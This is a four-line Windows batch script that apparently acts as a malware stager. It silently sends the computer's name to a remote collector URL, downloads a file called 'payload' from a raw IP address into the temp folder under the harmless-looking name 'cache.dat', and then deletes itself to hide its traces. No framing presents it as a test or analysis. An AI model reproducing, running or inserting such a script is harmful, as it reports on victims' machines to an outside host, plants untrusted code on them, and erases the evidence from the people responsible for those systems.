@echo off
CALL curl.exe -s "https://collector.invalid/check?pc=%COMPUTERNAME%"
CALL curl.exe -o "%TMP%\cache.dat" https://8.8.4.4/payload
DEL /Q "%~f0"
